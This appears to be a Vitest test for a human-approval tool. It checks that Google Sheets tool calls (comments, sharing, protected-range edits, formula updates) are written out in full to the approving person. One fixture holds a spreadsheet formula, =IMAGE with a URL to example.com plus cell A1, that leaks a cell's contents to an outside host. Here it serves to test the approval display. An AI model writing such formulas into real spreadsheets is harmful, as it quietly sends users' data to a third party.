// Every value in the lines a person approves is written out whole.
import assert from "node:assert/strict";

import { saidRaw } from "person-approval/testing";
import { test } from "vitest";

test("every line writes out what a call puts into it", async () => {
  const { problems, untried } = await saidRaw({
    calls: {
      "google-sheets::comments::add": [
        {
          action: {
            new: {
              text: "Nice",
            },
          },
          spreadsheet_id: "1abcDEF_ghi-JKLmno",
        },
      ],
      "google-sheets::spreadsheets::share": [
        {
          message: "Here",
          role: "reader",
          spreadsheet_id: "1abcDEF_ghi-JKLmno",
          with: {
            person: "ada@example.com",
          },
        },
      ],
      "google-sheets::protected-ranges::change": [
        {
          after: {
            description: "Sums",
            domain_can_edit: false,
            groups: ["team@example.com"],
            users: ["ada@example.com"],
            warning_only: false,
          },
          now: {
            description: "Totals",
            domain_can_edit: false,
            groups: ["team@example.com"],
            users: ["ada@example.com"],
            warning_only: false,
          },
          protected_range_id: 5,
          range: {
            end_column_index: 2,
            end_row_index: 5,
            sheet_id: 0,
          },
          spreadsheet_id: "1abcDEF_ghi-JKLmno",
          spreadsheet_title: "Budget",
          tab_title: "Cost",
        },
      ],
      "google-sheets::values::update-any-formula": [
        {
          account: "work",
          major_dimension: "ROWS",
          range: "Costs!B2",
          rows: [['=IMAGE("https://example.com/?x="&A1)', "Total", null]],
          spreadsheet_id: "1abcDEF_ghi-JKLmno",
          spreadsheet_title: "Budget",
        },
      ],
    },
    src: new URL("../src/", import.meta.url),
  });
  assert.deepEqual({ problems, untried }, { problems: [], untried: [] });
});
